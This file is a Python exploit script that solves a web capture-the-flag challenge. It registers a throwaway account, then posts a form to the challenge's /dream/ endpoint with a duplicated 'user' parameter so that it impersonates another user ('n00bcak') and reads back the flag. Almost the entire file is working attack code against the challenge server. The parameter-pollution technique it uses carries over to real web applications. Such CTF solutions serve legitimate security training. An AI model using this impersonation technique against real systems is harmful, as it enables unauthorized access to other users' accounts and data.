#!/usr/bin/env python3
import argparse
import html
import http.cookiejar
import os
import re
import secrets
import sys
import urllib.error
import urllib.parse
import urllib.request


FLAG_RE = re.compile(r"grey\{.*\}", re.DOTALL)


def post_form(opener, url, fields):
    body = urllib.parse.urlencode(fields).encode()
    req = urllib.request.Request(
        url,
        data=body,
        headers={"Content-Type": "application/x-www-form-urlencoded"},
        method="POST",
    )
    with opener.open(req, timeout=8) as res:
        return res.read().decode("utf-8", "replace")


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("base", nargs="?", default="http://challs.nusgreyhats.org:33067")
    parser.add_argument("--nonce", default=os.environ.get("VERIFY_NONCE") or secrets.token_hex(8))
    args = parser.parse_args()

    base = args.base.rstrip("/")
    username = "codex_" + secrets.token_hex(8)
    password = secrets.token_urlsafe(18)

    jar = http.cookiejar.CookieJar()
    authed = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))

    post_form(authed, base + "/register/", {"user": username, "password": password})

    unauth = urllib.request.build_opener()
    exploit_fields = [
        ("user", "n00bcak"),
        ("user", username),
        ("password", password),
        ("text", "nonce:" + args.nonce),
    ]
    body = urllib.parse.urlencode(exploit_fields).encode()
    req = urllib.request.Request(
        base + "/dream/",
        data=body,
        headers={"Content-Type": "application/x-www-form-urlencoded"},
        method="POST",
    )
    try:
        with unauth.open(req, timeout=8) as res:
            page = res.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:
        page = exc.read().decode("utf-8", "replace")
        raise SystemExit(f"exploit POST failed: HTTP {exc.code}\n{page[:1000]}")

    match = re.search(r"<pre>(.*?)</pre>", page, re.DOTALL)
    if not match:
        raise SystemExit("no dream <pre> found in response\n" + page[:1000])

    dream = html.unescape(match.group(1)).strip()
    flag_match = FLAG_RE.fullmatch(dream)
    if not flag_match:
        raise SystemExit(f"dream did not match flag format: {dream!r}")

    print(f"NONCE={args.nonce}")
    print(f"FLAG={dream}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
